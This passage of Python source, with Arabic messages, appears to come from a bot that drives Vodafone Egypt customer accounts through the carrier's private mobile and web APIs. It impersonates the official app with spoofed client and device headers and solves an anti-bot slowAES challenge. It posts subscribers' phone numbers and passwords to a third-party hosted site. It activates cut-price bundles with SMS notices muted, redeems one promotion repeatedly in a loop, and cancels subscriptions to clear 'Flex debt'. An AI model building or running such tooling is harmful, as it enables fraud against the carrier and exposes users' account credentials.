            "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-EG,en;q=0.9,ar;q=0.8",
        "Cache-Control": "no-cache",
    }

    def __init__(self, phone_number: str, password: str):
        self.phone_number = phone_number
        self.password = password
        self.session = create_turbo_session()

    @staticmethod
    def _solve_challenge(page_html: str) -> str:
        """فك تشفير تحدي slowAES."""
        import binascii
        from Crypto.Cipher import AES as _AES

        matches = re.findall(r'toNumbers\("([a-f0-9]+)"\)', page_html)
        if len(matches) < 3:
            raise ValueError("لم يتم العثور على متغيرات التحدي")
        key = binascii.unhexlify(matches[0])
        iv = binascii.unhexlify(matches[1])
        enc = binascii.unhexlify(matches[2])
        cipher = _AES.new(key, _AES.MODE_CBC, iv=iv)
        return binascii.hexlify(cipher.decrypt(enc).rstrip(b"\x00")).decode()

    @staticmethod
    def _extract_status(page_html: str) -> str:
        m = re.search(r'<div[^>]*class=["\']status["\'][^>]*>(.*?)</div>', page_html, re.DOTALL)
        if m:
            return re.sub(r"<[^>]+>", "", m.group(1).strip())
        m2 = re.search(
            r'<div[^>]*class=["\'].*error.*["\'][^>]*>(.*?)</div>',
            page_html,
            re.IGNORECASE | re.DOTALL,
        )
        if m2:
            return re.sub(r"<[^>]+>", "", m2.group(1).strip())
        return ""

    def _run_sync(self) -> str:
        try:
            initial = self.session.get(self.BASE_URL, params=self.PARAMS, headers=self.HEADERS, timeout=20)
            if "slowAES.decrypt" in initial.text or "toNumbers" in initial.text:
                cookie_value = self._solve_challenge(initial.text)
                self.session.cookies.set("__test", cookie_value, domain=".meddo.great-site.net")
                self.session.get(self.BASE_URL, params=self.PARAMS, headers=self.HEADERS, timeout=20)

            hdrs = dict(self.HEADERS)
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
            payload = {"number": self.phone_number, "password": self.password}
            response = self.session.post(
                self.BASE_URL,
                params=self.PARAMS,
                data=payload,
                headers=hdrs,
                allow_redirects=True,
                timeout=30,
            )
            status = self._extract_status(response.text)
            if status:
                return status
            txt = response.text.lower()
            if "success" in txt or "نجاح" in txt:
                return "✅ تمت العملية بنجاح"
            if "error" in txt or "خطأ" in txt:
                return "❌ فشلت العملية"
            return "⚠️ حالة غير معروفة من السيرفر"
        except requests.exceptions.Timeout:
            return "❌ انتهت مهلة الاتصال. جرّب تاني."
        except ImportError:
            return (
                "❌ محتاج مكتبة pycryptodome لتنفيذ slowAES.\n"
                "ثبّتها بالأمر: pip install pycryptodome"
            )
        except Exception as exc:  # noqa: BLE001
            return f"❌ خطأ: {exc}"
        finally:
            try:
                self.session.close()
            except Exception:
                pass


async def _check_14pt_eligible(token: str, phone: str) -> Tuple[bool, Optional[str]]:
    """التحقق من أهلية الخط للتحويل لنظام 14 قرش عبر eligibleProductOffering.
    يرجّع (True, encProductId) لو العرض مؤهل، أو (False, None) لو غير مؤهل.
    """
    url = f"{VODAFONE_WEB}/epo/eligibleProductOffering"
    params = {
        "type": "Tarrifs",
        "parts.customerAccount.type": "Consumer",
        "customerAccountId": phone,
    }
    fp = get_sticky_fingerprint(phone)
    headers = build_web_headers(
        phone, token, lang="EN",
        referer="https://web.vodafone.com.eg/spa/flexHome",
        extra=WEB_MIGRATION_EXTRA_HEADERS,
    )
    status, data, raw = await async_request(
        "GET", url, headers=headers, params=params, timeout=30
    )
    if status != 200 or not isinstance(data, list):
        return False, None
    # البحث عن عرض Worry_Free_14PT في العروض المتاحة واستخراج encProductId ديناميكياً
    for group in data:
        if not isinstance(group, dict):
            continue
        parts = group.get("parts") if isinstance(group.get("parts"), dict) else {}
        for offering in parts.get("productOffering") or []:
            if not isinstance(offering, dict):
                continue
            ids = offering.get("id") or []
            product_id = None
            enc_id = None
            for id_item in ids:
                if isinstance(id_item, dict):
                    if id_item.get("schemeID") == "ProductID":
                        product_id = str(id_item.get("value") or "")
                    elif id_item.get("schemeName") == "EncProductID":
                        enc_id = str(id_item.get("value") or "")
            if product_id == "Worry_Free_14PT" and enc_id:
                return True, enc_id
    return False, None


async def convert_to_14_qirsh(phone: str, password: str) -> str:
    """تحويل الخط لنظام 14 قرش عبر ريكوست الويب الجديد (Tariff -> pom/productOrder).
    يُستخدم من قبل: ريح بالك، تحويل 14 قرش عادي، تحويل 14 قرش slowAES.
    """
    try:
        # تسجيل الدخول للحصول على التوكن
        token, _ = await login_vodafone(phone, password, "main")
    except Exception as exc:
        return f"❌ فشل تسجيل الدخول للتحويل: {exc}"

    clean_tok = _clean_bearer(token)
    fp = get_sticky_fingerprint(phone)

    # --- الخطوة 1: التحقق من أهلية الخط للتحويل لنظام 14 قرش ---
    eligible, dynamic_enc_id = await _check_14pt_eligible(token, phone)
    if not eligible:
        logger.warning(f"[RIHA_14PT] Not eligible for {mask_phone(phone)}")
        return "❌ خطك غير مؤهل للتحويل لنظام 14 قرش حالياً. تأكد من أن النظام الحالي يدعم التحويل أو تواصل مع خدمة العملاء."

    # استخدام encProductId الديناميكي من رد ال GET، مع fallback على الثابت إن لم يتوفر
    enc_product_id = dynamic_enc_id or FLEX_14PT_ENC_PRODUCT_ID

    headers = build_base_headers(
        {
            "Authorization": f"Bearer {clean_tok}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "Tariff",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    # رؤوس إضافية من الريكوست الفعلي
    headers.update(
        {
            "x-agent-operatingsystem": "17",
            "clientId": "AnaVodafoneAndroid",
            "x-agent-version": "2026.8.4",
            "x-agent-build": "1208",
            "Accept": "application/json",
            "Accept-Language": "ar",
            "Content-Type": "application/json; charset=UTF-8",
            "User-Agent": "okhttp/4.12.0",
        }
    )

    # استخراج CurrentTariffID من التوكن للrelatedParty
    jwt_info = extract_jwt_userinfo(token)
    current_tariff_id = jwt_info.get("service_class_code") or "470"

    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "add",
                "id": "Worry_Free_14PT",
                "itemPrice": [
                    {
                        "name": "OriginalPrice",
                        "price": {"taxIncludedAmount": {"unit": "LE", "value": "0"}},
                    }
                ],
                "product": {
                    "characteristic": [
                        {"name": "TariffRank", "value": "6"},
                        {"name": "TariffID", "value": "723"},
                        {"name": "Quota", "value": ""},
                        {"name": "Validity", "@type": "MONTH", "value": ""},
                        {"name": "InterventionFlag", "value": "0"},
                        {"name": "DestNoOfSeats", "value": ""},
                    ],
                    "encProductId": enc_product_id,
                    "productSpecification": [
                        {"id": "ConsumerType", "name": "Category"},
                        {"id": "0", "name": "RatePlanType"},
                        {"id": "Other", "name": "BundleType"},
                    ],
                    "relatedParty": [
                        {
                            "id": phone,
                            "name": "MSISDN",
                            "@referredType": "prepaid",
                            "role": "Subscriber",
                        },
                        {
                            "id": str(current_tariff_id),
                            "name": "TariffID",
                            "@referredType": "prepaid",
                            "role": "TariffID",
                        },
                    ],
                },
                "eCode": 0,
            }
        ],
        "@type": "Tariff",
    }

    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=35
    )

    if status in (200, 201, 202):
        logger.info(f"[RIHA_14PT] Success for {mask_phone(phone)} status={status}")
        return "✅ تم تحويل الخط لنظام 14 قرش (ريح بالك) بنجاح 🎉"

    reason = ""
    code = ""
    if isinstance(data, dict):
        reason = str(data.get("reason") or data.get("message") or "")
        code = str(data.get("code") or "")

    # معالجة مخصصة لخطأ 403 / Action Not Permitted
    if status == 403 or code == "2001" or "not permitted" in reason.lower():
        logger.warning(f"[RIHA_14PT] Not permitted for {mask_phone(phone)}: {reason}")
        return "❌ غير مسموح بتنفيذ عملية التحويل على خطك حالياً (كود 2001). قد تحتاج لتغيير نظام الخط أولاً أو التواصل مع فودافون."

    logger.warning(f"[RIHA_14PT] Failed for {mask_phone(phone)} status={status} code={code} reason={reason[:200]}")
    return f"❌ فشل التحويل لنظام 14 قرش (كود {status}) {reason[:150]}"


# ==============================================================================
#  4.17  فليكس 260 بـ 20 جنيه
# ==============================================================================
async def activate_flex_260_20(phone: str, password: str) -> Dict[str, Any]:
    """تفعيل باقة فليكس 260 بسعر 20 جنيه."""
    try:
        token, _ = await login_vodafone(phone, password, "discount")
    except Exception as exc:  # noqa: BLE001
        return {"success": False, "message": str(exc)}

    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "FlexACPRenewal",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "id": "Flex_17.5_2019",
                "product": {
                    "characteristic": [
                        {"name": "PaymentMethod", "value": "ACP"},
                        {"name": "ACP", "value": "True"},
                        {"name": "SMSID", "value": "MUTE_SMS"},
                    ],
                    "encProductId": os.getenv("FLEX_260_20_ENC", ""),
                    "id": "Flex_17.5_2019",
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "FlexACPRenewal",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=35
    )
    code = str(data.get("code") or "") if isinstance(data, dict) else ""
    reason = str(data.get("reason") or data.get("message") or "") if isinstance(data, dict) else ""
    if status in (200, 201, 202) or code == "3999":
        return {"success": True, "message": "✅ تم تفعيل فليكس 260 بـ 20 جنيه 🎉"}
    return {"success": False, "message": f"❌ فشل التفعيل (كود {status}) {reason[:120]}"}


# ==============================================================================
#  4.18  فليكس 21000 (نظام 2024)
# ==============================================================================
async def activate_flex_21000(token: str, phone: str) -> Dict[str, Any]:
    """تفعيل باقة فليكس 21000 (RX_Flex_2024_637)."""
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "paymentFlex",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "id": "RX_Flex_2024_637",
                "product": {
                    "characteristic": [
                        {"name": "PaymentMethod", "value": "ACP"},
                        {"name": "ACP", "value": "True"},
                        {"name": "SMSID", "value": "MUTE_SMS"},
                        {"name": "ExecutionType", "value": "Sync"},
                    ],
                    "id": "RX_Flex_2024_637",
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "paymentFlex",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=35
    )
    if status in (200, 201, 202):
        return {"success": True, "message": "✅ تم تفعيل فليكس 21000 بنجاح 🎉"}
    reason = str(data.get("reason") or data.get("message") or "") if isinstance(data, dict) else ""
    return {"success": False, "message": f"❌ فشل التفعيل (كود {status}) {reason[:120]}"}


# ==============================================================================
#  4.19  قرض الباقات (Note Packages)
# ==============================================================================
async def request_note_package_loan(token: str, phone: str, package_id: str = "Note_2024") -> Dict[str, Any]:
    """طلب قرض باقة (Note) من فودافون."""
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "LoanProduct",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "id": package_id,
                "product": {
                    "id": package_id,
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "LoanProduct",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=30
    )
    if status in (200, 201, 202):
        return {"success": True, "message": "✅ تم إرسال طلب قرض الباقة."}
    reason = str(data.get("reason") or data.get("message") or "") if isinstance(data, dict) else ""
    return {"success": False, "message": f"❌ فشل طلب القرض (كود {status}) {reason[:120]}"}


async def process_note_flex_15(phone: str, password: str) -> Dict[str, Any]:
    """تفعيل نوت فليكس 15."""
    try:
        token, _ = await login_vodafone(phone, password, "discount")
    except Exception as exc:  # noqa: BLE001
        return {"success": False, "message": str(exc)}

    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "FlexACPRenewal",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "id": "Flex_15_Note",
                "product": {
                    "characteristic": [
                        {"name": "PaymentMethod", "value": "ACP"},
                        {"name": "ACP", "value": "True"},
                        {"name": "SMSID", "value": "MUTE_SMS"},
                    ],
                    "id": "Flex_15_Note",
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "FlexACPRenewal",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=30
    )
    if status in (200, 201, 202):
        return {"success": True, "message": "✅ تم تفعيل نوت فليكس 15."}
    reason = str(data.get("reason") or data.get("message") or "") if isinstance(data, dict) else ""
    return {"success": False, "message": f"❌ فشل التفعيل (كود {status}) {reason[:120]}"}


# ==============================================================================
#  4.20  ريح بالك (نظام 14 قرش كامل)
# ==============================================================================
async def execute_riha_balak_offer(phone: str, password: str) -> Dict[str, Any]:
    """تفعيل نظام ريح بالك (14 قرش لكل حاجة)."""
    result = await convert_to_14_qirsh(phone, password)
    ok = "✅" in result
    return {"success": ok, "message": result}


# ==============================================================================
#  4.21  عروض 365
# ==============================================================================
async def get_365_offers(token: str, phone: str) -> List[Dict[str, Any]]:
    """جلب عروض 365 المتاحة عبر ريكوست promotion المحدث."""
    url = f"{VODAFONE_API}/promo/promotion?%40type=Promo&%24.context.type=offerstab"
    fp = get_sticky_fingerprint(phone)
    headers = {
        "Authorization": f"Bearer {_clean_bearer(token)}",
        "msisdn": phone,
        "api-version": "v2",
        "channel": "MOBILE",
        "useCase": "Promo",
        "clientId": "AnaVodafoneAndroid",
        "x-agent-operatingsystem": "17",
        "x-agent-device": fp["device_model"],
        "x-agent-version": "2026.8.4",
        "x-agent-build": "1208",
        "device-id": fp["device_id"],
        "Content-Type": "application/json",
        "Accept": "application/json",
        "Accept-Language": "ar",
        "Host": "mobile.vodafone.com.eg",
        "Connection": "Keep-Alive",
        "Accept-Encoding": "gzip",
        "User-Agent": "okhttp/4.12.0",
    }
    status, data, raw = await async_request("GET", url, headers=headers, timeout=30)
    if status != 200 or not isinstance(data, list):
        logger.warning(f"[GET_365_OFFERS] Failed for {mask_phone(phone)} status={status}")
        return []

    offers: List[Dict[str, Any]] = []
    for it in data:
        if not isinstance(it, dict):
            continue
        pid = it.get("id") or it.get("promoId") or it.get("promotionId")
        name = it.get("name") or it.get("description") or str(pid)

        # استخراج السعر من pattern[0].price.value
        price = None
        pattern = it.get("pattern") or []
        if isinstance(pattern, list) and pattern:
            first_pat = pattern[0] if isinstance(pattern[0], dict) else {}
            p = first_pat.get("price") or {}
            price = p.get("value")
            if price is None:
                # محاولة من promotionPrices
                promo_prices = first_pat.get("promotionPrices") or []
                for pp in promo_prices:
                    if isinstance(pp, dict):
                        chars = pp.get("priceCharacteristics") or []
                        for c in chars:
                            if isinstance(c, dict) and c.get("name") == "amountToPay":
                                price = c.get("value")
                                break
                        if price is not None:
                            break

        # استخراج redemptionCode من characteristics
        redemption_code = ""
        chars = it.get("characteristics") or []
        if isinstance(chars, list):
            for c in chars:
                if isinstance(c, dict) and c.get("name") == "redemptionCode":
                    redemption_code = str(c.get("value") or "")
                    break

        if pid:
            offers.append(
                {
                    "id": str(pid),
                    "name": str(name),
                    "price": price,
                    "redemption_code": redemption_code,
                    "raw": it,
                }
            )
    logger.info(f"[GET_365_OFFERS] Found {len(offers)} offers for {mask_phone(phone)}")
    return offers[:30]


async def activate_365_offer(token: str, phone: str, promo_id: str) -> Dict[str, Any]:
    """تفعيل عرض 365 عبر ريكوست PATCH المحدث على /promo/promotion/{promo_id}."""
    fp = get_sticky_fingerprint(phone)
    url = f"{VODAFONE_API}/promo/promotion/{promo_id}"
    headers = {
        "Authorization": f"Bearer {_clean_bearer(token)}",
        "msisdn": phone,
        "api-version": "v2",
        "channel": "MOBILE",
        "useCase": "Promo",
        "clientId": "AnaVodafoneAndroid",
        "x-agent-operatingsystem": "17",
        "x-agent-device": fp["device_model"],
        "x-agent-version": "2026.8.4",
        "x-agent-build": "1208",
        "device-id": fp["device_id"],
        "Accept": "application/json",
        "Accept-Language": "ar",
        "Content-Type": "application/json; charset=UTF-8",
        "Host": "mobile.vodafone.com.eg",
        "Connection": "Keep-Alive",
        "Accept-Encoding": "gzip",
        "User-Agent": "okhttp/4.12.0",
    }
    payload = {
        "channel": {"id": "0"},
        "characteristics": [{"name": "Param6", "value": "0"}],
        "context": {"type": "offerstabV2"},
        "@type": "Promo",
    }
    status, data, raw = await async_request("PATCH", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 202, 204):
        logger.info(f"[ACTIVATE_365_OFFER] Success for {mask_phone(phone)} promo_id={promo_id} status={status}")
        return {"success": True, "message": "✅ تم تفعيل العرض بنجاح."}
    reason = str(data.get("reason") or data.get("message") or "") if isinstance(data, dict) else ""
    logger.warning(f"[ACTIVATE_365_OFFER] Failed for {mask_phone(phone)} promo_id={promo_id} status={status} reason={reason[:200]}")
    return {"success": False, "message": f"❌ فشل تفعيل العرض (كود {status}) {reason[:120]}"}


# ==============================================================================
#  4.22  هدايا فودافون (ORA — 6 هدايا)
# ==============================================================================
async def redeem_vodafone_gifts(phone: str, password: str, count: int = 6) -> Dict[str, Any]:
    """تفعيل 6 هدايا فودافون المتتالية (ORA)."""
    try:
        token, _ = await login_vodafone(phone, password, "discount")
    except Exception as exc:  # noqa: BLE001
        return {"success": False, "message": str(exc)}

    url = "https://mobile.vodafone.com.eg/mobile-app/promo/unifiedRedeemPromo?lang=ar"
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "Content-Type": "application/json",
            "Accept-Language": "ar",
        },
        fingerprint_msisdn=phone,
    )
    promo_data = {
        "promoId": "2633",
        "channelId": "1",
        "wlistId": "2553",
        "contextualPromoId": "13",
        "triggerId": "189",
        "param3": "0.5",
        "param4": "1",
        "param6": "0",
        "param1": "5",
        "param2": "50",
    }
    ok_count = 0
    lines: List[str] = []
    for i in range(count):
        status, data, raw = await async_request("POST", url, headers=headers, json_body=promo_data, timeout=25)
        if status == 200:
            ok_count += 1
            lines.append(f"✅ الهدية {i + 1}: نجحت")
        else:
            lines.append(f"❌ الهدية {i + 1}: فشلت (كود {status})")
        await asyncio.sleep(0.7)

    return {
        "success": ok_count > 0,
        "message": f"🎁 تم تفعيل {ok_count} من {count} هدايا\n" + "\n".join(lines),
    }


# ==============================================================================
#  4.23  هدايا البوت (Promo 2633 عبر unifiedEligiblityPromo)
# ==============================================================================
async def get_available_gifts(token: str, phone: str) -> List[Dict[str, Any]]:
    """جلب الهدايا المتاحة من فودافون."""
    url = (
        "https://mobile.vodafone.com.eg/mobile-app-upgrade/promo/unifiedEligiblityPromo"
        f"?lang=ar&msisdn={phone}&promoId=2633"
    )
    headers = build_base_headers(
        {"Authorization": f"Bearer {_clean_bearer(token)}", "msisdn": phone, "Accept-Language": "ar"},
        fingerprint_msisdn=phone,
    )
    status, data, raw = await async_request("GET", url, headers=headers, timeout=25)
    if status != 200 or not isinstance(data, (dict, list)):
        return []

    gifts: List[Dict[str, Any]] = []

    def walk(obj: Any) -> None:
        if isinstance(obj, dict):
            if obj.get("promoId") or obj.get("giftName") or obj.get("name"):
                gid = obj.get("promoId") or obj.get("id")
                if gid:
                    gifts.append(
                        {
                            "id": str(gid),
                            "name": str(obj.get("giftName") or obj.get("name") or "هدية"),
                            "desc": str(obj.get("description") or ""),
                            "raw": obj,
                        }
                    )
            for v in obj.values():
                walk(v)
        elif isinstance(obj, list):
            for it in obj:
                walk(it)

    walk(data)
    seen = set()
    unique = []
    for g in gifts:
        if g["id"] not in seen:
            seen.add(g["id"])
            unique.append(g)
    return unique[:20]


async def purchase_gift(token: str, phone: str, promo_id: str) -> Dict[str, Any]:
    """تفعيل هدية محددة."""
    url = "https://mobile.vodafone.com.eg/mobile-app-upgrade/promo/unifiedRedeemPromo?lang=ar"
    headers = build_base_headers(
        {"Authorization": f"Bearer {_clean_bearer(token)}", "msisdn": phone, "Accept-Language": "ar"},
        fingerprint_msisdn=phone,
    )
    payload = {
        "promoId": str(promo_id),
        "channelId": "1",
        "wlistId": "2553",
        "contextualPromoId": "13",
        "triggerId": "189",
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=25)
    if status == 200:
        return {"success": True, "message": "🎁 تم تفعيل الهدية بنجاح."}
    reason = str(data.get("reason") or data.get("message") or "") if isinstance(data, dict) else ""
    return {"success": False, "message": f"❌ فشل تفعيل الهدية (كود {status}) {reason[:120]}"}


# ==============================================================================
#  4.24  التجديد التلقائي للباقة
# ==============================================================================
async def renew_flex_bundle(token: str, phone: str, bundle_id: Optional[str] = None) -> Dict[str, Any]:
    """تجديد الباقة الحالية تلقائياً باكتشاف الباقة من الاشتراكات أو التوكن."""
    if not bundle_id:
        ok, data = await get_subscriptions(token, phone)
        if ok:
            subs = parse_subscriptions(data)
            for s in subs:
                sid = str(s.get("id") or "")
                if "Flex_" in sid:
                    bundle_id = sid
                    break

    if not bundle_id:
        # اكتشاف ديناميكي من serviceClassCode في التوكن
        sc = extract_jwt_userinfo(token).get("service_class_code") or ""
        if sc:
            for pair in FLEX_BUNDLES.values():
                for cand in pair:
                    if cand.endswith(f"_{sc}"):
                        bundle_id = cand
                        break
                if bundle_id:
                    break

    bundle_id = bundle_id or "Flex_2024_637"
    success, msg = await activate_flex_bundle(phone, token, bundle_id)
    return {"success": success, "message": msg}


# ==============================================================================
#  4.25  حذف مديونية فليكس 21000
# ==============================================================================
async def delete_flex_debt(token: str, phone: str) -> Dict[str, Any]:
    """محاولة إزالة مديونية فليكس 21000 عبر إلغاء الباقة المعلّقة."""
    ok, data = await get_subscriptions(token, phone)
    if not ok:
        return {"success": False, "message": "تعذر جلب الاشتراكات."}
    subs = parse_subscriptions(data)
    removed = 0
    for s in subs:
        sid = str(s.get("id") or "")
        if "21000" in sid or "Flex_2024_637" in sid:
            success, msg = await cancel_subscription(token, phone, sid)
            if success:
                removed += 1
    if removed:
        return {"success": True, "message": f"✅ تم إلغاء {removed} اشتراك مرتبط بمديونية فليكس."}
    return {"success": False, "message": "ℹ️ مفيش مديونية فليكس ظاهرة على الخط."}


# ==============================================================================
#  القسم 4 (ج) : محرك العيلة / VIP  +  محرك الإنترنت
# ==============================================================================

FAMILY_URL = f"{VODAFONE_API}/cg/customerGroupAPI/customerGroup"
FAMILY_URL_WEB = f"{VODAFONE_WEB}/cg/customerGroupAPI/customerGroup"


# ==============================================================================
#  4.26  جلب أعضاء العيلة وصلاحية الباقة (محدّث بالريكوست الجديد)
# ==============================================================================
async def get_family_members(token: str, msisdn: str, silent: bool = False) -> Dict[str, Any]:
    """
    جلب بيانات العيلة كاملة: الصلاحية (باقي كام يوم)، إجمالي الفليكسات،
    حصة المالك، الأعضاء النشطين، والدعوات المعلّقة وتاريخ انتهائها.
    """
    empty: Dict[str, Any] = {
        "active": [],
        "pending": [],
        "owner": None,
        "owner_flex": None,
        "total_flex": None,
        "validity_from": "",
        "validity_to": "",
        "days_left": None,
        "max_members": 0,
        "active_count": 0,
        "pending_count": 0,
        "sum_active_flex": 0,
        "sum_pending_flex": 0,
        "package_id": "",
        "template_id": "47",
    }

    web_headers = build_web_headers(
        msisdn, token, lang="EN", referer="https://web.vodafone.com.eg/spa/familySharing"
    )
    jwt_info = extract_jwt_userinfo(token)

    # 1) المحاولة الأساسية على بوابة الويب بالباراميتر الجديد للمالك
    primary_params = (
        {"type": "Family", "$.parts.member.type": "owner"}
        if jwt_info.get("is_owner", True)
        else {"type": "Family"}
    )
    status, data, raw = await async_request(
        "GET", FAMILY_URL_WEB, headers=web_headers, params=primary_params, timeout=25
    )

    # 2) لو مفيش بيانات نجرب على الويب بدون فلتر owner (لو الخط عضو مش مالك)
    if (status != 200 or not data) and "$.parts.member.type" in primary_params:
        status, data, raw = await async_request(
            "GET", FAMILY_URL_WEB, headers=web_headers, params={"type": "Family"}, timeout=25
        )

    # 3) fallback أخير على سيرفر الموبايل لو الويب لم يستجب
    if status != 200 or not data:
        mob_headers = build_base_headers(
            {"Authorization": f"Bearer {_clean_bearer(token)}", "api-version": "v2", "msisdn": msisdn},
            fingerprint_msisdn=msisdn,
        )
        status, data, raw = await async_request(
            "GET", FAMILY_URL, headers=mob_headers, params={"type": "Family"}, timeout=25
        )

    if status == 404 or not data:
        return empty
    if status != 200:
        if silent:
            return empty
        raise ValueError(f"فشل جلب العيلة (كود {status})")

    result = data[0] if isinstance(data, list) and data else data
    if not isinstance(result, dict):
        return empty

    # استخراج PackageID و TemplateID من category
    cat_map: Dict[str, str] = {}
    for cat in result.get("category") or []:
        if isinstance(cat, dict) and cat.get("listHierarchyId") and cat.get("value") is not None:
            cat_map[str(cat["listHierarchyId"])] = str(cat["value"])

    # استخراج صلاحية الباقة وعدد الأيام المتبقية
    vp = result.get("validityPeriod") if isinstance(result.get("validityPeriod"), dict) else {}
    from_date = str((vp.get("fromDate") or {}).get("date") or "")[:10] if isinstance(vp.get("fromDate"), dict) else ""
    to_date = str((vp.get("toDate") or {}).get("date") or "")[:10] if isinstance(vp.get("toDate"), dict) else ""
    days_left: Optional[int] = None
    if to_date:
        try:
            end_dt = datetime.strptime(to_date, "%Y-%m-%d").date()
            days_left = (end_dt - now_cairo().date()).days
        except Exception:
            pass

    parts = result.get("parts") if isinstance(result.get("parts"), dict) else {}
    chars_wrapper = parts.get("characteristicsValue") if isinstance(parts.get("characteristicsValue"), dict) else {}
    chars_map: Dict[str, str] = {}
    for ch in chars_wrapper.get("characteristicsValue") or []:
        if isinstance(ch, dict) and ch.get("characteristicName"):
            chars_map[str(ch["characteristicName"])] = str(ch.get("value") or "")

    def _to_int(val: Any, default: int = 0) -> int:
        try:
            return int(float(str(val).replace(",", "")))
        except Exception:
            return default

    owner_phone: Optional[str] = None
    owner_flex: Optional[int] = None
    active: List[Dict[str, Any]] = []
    pending_raw: List[Dict[str, Any]] = []

    for m in parts.get("member") or []:
        if not isinstance(m, dict):
            continue
        phone = next(
            (i.get("value") for i in (m.get("id") or []) if isinstance(i, dict) and i.get("schemeName") == "MSISDN"),
            None,
        )
        if not phone:
            continue
        phone_local = convert_to_local(str(phone))

        m_char_obj = m.get("characteristic") if isinstance(m.get("characteristic"), dict) else {}
        m_chars: Dict[str, str] = {}
        for ch in m_char_obj.get("characteristicsValue") or []:
            if isinstance(ch, dict) and ch.get("characteristicName"):
                m_chars[str(ch["characteristicName"])] = str(ch.get("value") or "")

        flex_value = m_chars.get("flex")
        status_code = str(m.get("status") or "")

        if m.get("type") == "Owner":
            owner_phone = phone_local
            if flex_value is not None:
                owner_flex = _to_int(flex_value)
            continue

        if status_code == "1":
            active.append({"phone": phone_local, "flex": flex_value, "status": status_code})
        elif status_code == "5":
            exp_raw = m_chars.get("invitationExpireDate", "")
            pending_raw.append(
                {
                    "phone": phone_local,
                    "flex": flex_value,
                    "expire_date": exp_raw[:10] if exp_raw else "",
                }
            )

    pending_dict: Dict[str, List[Dict[str, Any]]] = defaultdict(list)
    for p in pending_raw:
        pending_dict[p["phone"]].append(p)

    pending = [
        {
            "phone": phone,
            "flex": items[0].get("flex"),
            "expire_date": items[0].get("expire_date", ""),
            "count": len(items),
        }
        for phone, items in pending_dict.items()
    ]

    return {
        "active": active,
        "pending": pending,
        "owner": owner_phone,
        "owner_flex": owner_flex,
        "total_flex": chars_map.get("totalflex"),
        "validity_from": from_date,
        "validity_to": to_date,
        "days_left": days_left,
        "max_members": _to_int(chars_map.get("maxMembers")),
        "active_count": _to_int(chars_map.get("activeMembers"), len(active)),
        "pending_count": _to_int(chars_map.get("pendingMembers"), len(pending)),
        "sum_active_flex": _to_int(chars_map.get("SumActiveflex")),
        "sum_pending_flex": _to_int(chars_map.get("SumPendingflex")),
        "package_id": cat_map.get("PackageID") or cat_map.get("TierID") or "",
        "template_id": cat_map.get("TemplateID") or "47",
    }


async def get_family_owner(token: str, msisdn: str) -> Optional[str]:
    """جلب رقم صاحب العيلة (Owner) من بيانات المجموعة."""
    fam = await get_family_members(token, msisdn, silent=True)
    return fam.get("owner")


# ==============================================================================
#  4.27  دعوة عضو جديد
# ==============================================================================
async def send_invitation(token: str, owner_msisdn: str, member_phone: str, percentage: int) -> bool:
    """إرسال دعوة انضمام للعيلة بنسبة توزيع معيّنة (بـ PackageID ديناميكي من التوكن)."""
    pkg_id = extract_jwt_userinfo(token).get("service_class_code") or "523"
    headers = build_base_headers(
        {"Authorization": f"Bearer {_clean_bearer(token)}", "msisdn": owner_msisdn},
        fingerprint_msisdn=owner_msisdn,
    )
    payload = {
        "category": [
            {"listHierarchyId": "PackageID", "value": str(pkg_id)},
            {"listHierarchyId": "TemplateID", "value": "47"},
            {"listHierarchyId": "TierID", "value": str(pkg_id)},
        ],
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "quotaDist1", "type": "percentage", "value": str(percentage)}
                ]
            },
            "member": [
